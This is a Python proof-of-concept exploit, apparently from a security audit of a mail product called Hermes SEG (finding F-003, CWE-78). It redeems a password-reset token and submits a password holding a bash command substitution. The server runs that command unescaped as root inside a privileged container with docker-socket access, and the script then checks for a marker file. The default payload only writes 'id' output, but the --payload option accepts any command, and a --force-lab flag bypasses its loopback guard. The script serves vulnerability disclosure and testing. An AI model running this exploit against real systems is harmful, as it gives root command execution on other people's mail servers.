#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
F-003 — Reset token + password -> command execution in the generated script
===========================================================================

Hermes SEG 261102, CWE-78. LAB ONLY.

After a successful LDAP reset, `reset_password.cfm` builds a `#!/bin/bash`
script that contains `docker exec -e OC_PASS="<trim(form.new_password)>" ...`,
chmods it and executes it. The password is never escaped, so a command
substitution in the password is evaluated by bash as root inside the
`hermes_commandbox` container (privileged, read-write docker socket).

Preconditions: a valid pending token for a mailbox whose
`mailboxes.nextcloud_enabled = 1` (install default 0), and the LDAP write must
succeed.

This script redeems the token, then checks the marker file written by the
injected command.

Usage:
  python3 f003_reset_rce.py --token <64-char-token>
  python3 f003_reset_rce.py --token ... --payload '$(id>/opt/hermes/tmp/f003_poc)'
"""

import argparse
import os
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LOOPBACK = {"127.0.0.1", "localhost", "::1"}
DEFAULT_BASE = "http://127.0.0.1:8888"
DEFAULT_MARKER_DIR = "/tmp/opencode/hermes-lab/config/hermes/opt/hermes/tmp"
DEFAULT_PAYLOAD = "$(id>/opt/hermes/tmp/f003_poc)"


def guard(base, force):
    host = urllib.parse.urlparse(base).hostname
    if host not in LOOPBACK and not force:
        sys.exit("refusing non-loopback target %r (use --force-lab for an isolated lab)" % host)
    return base.rstrip("/")


def http_post(url, form, timeout=40):
    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **kw):
            return None

    data = urllib.parse.urlencode(form).encode()
    req = urllib.request.Request(
        url,
        data=data,
        headers={
            "User-Agent": "hermes-lab-poc-f003/1.0",
            "Content-Type": "application/x-www-form-urlencoded",
        },
        method="POST",
    )
    opener = urllib.request.build_opener(NoRedirect)
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), dict(e.headers)
    except Exception as e:
        return 0, "ERROR: %s" % e, {}


def main():
    p = argparse.ArgumentParser(description="F-003 lab PoC (isolated lab only)")
    p.add_argument("--base", default=DEFAULT_BASE)
    p.add_argument("--token", required=True, help="pending reset token from F-002")
    p.add_argument("--payload", default=DEFAULT_PAYLOAD, help="8..64 char password payload")
    p.add_argument("--marker-dir", default=DEFAULT_MARKER_DIR)
    p.add_argument("--wait", type=int, default=25)
    p.add_argument("--timeout", type=int, default=40)
    p.add_argument("--force-lab", action="store_true")
    args = p.parse_args()
    base = guard(args.base, args.force_lab)

    if not 8 <= len(args.payload) <= 64:
        sys.exit("payload must be 8..64 characters (the application enforces this)")

    marker = os.path.join(args.marker_dir, "f003_poc")
    try:
        os.unlink(marker)
    except OSError:
        pass

    url = "%s/user-auth/reset_password.cfm" % base
    print("[*] POST %s (token=%s..., new_password=%r)" % (url, args.token[:8], args.payload))
    status, body, headers = http_post(
        url,
        {
            "action": "reset_password",
            "token": args.token,
            "new_password": args.payload,
            "confirm_password": args.payload,
        },
        args.timeout,
    )
    print("[*] HTTP %s (Location: %s)" % (status, headers.get("Location", "-")))

    deadline = time.time() + args.wait
    while time.time() < deadline and not os.path.exists(marker):
        time.sleep(1)

    if not os.path.exists(marker):
        print("[-] FAIL: marker %s not found" % marker)
        print("    require nextcloud_enabled=1 for the target mailbox and a successful LDAP write")
        return 1

    with open(marker) as fh:
        output = fh.read().strip()
    print("[+] marker %s: %s" % (marker, output[:120]))
    print("[+] PASS: the generated script executed the injected command as root")
    return 0


if __name__ == "__main__":
    sys.exit(main())
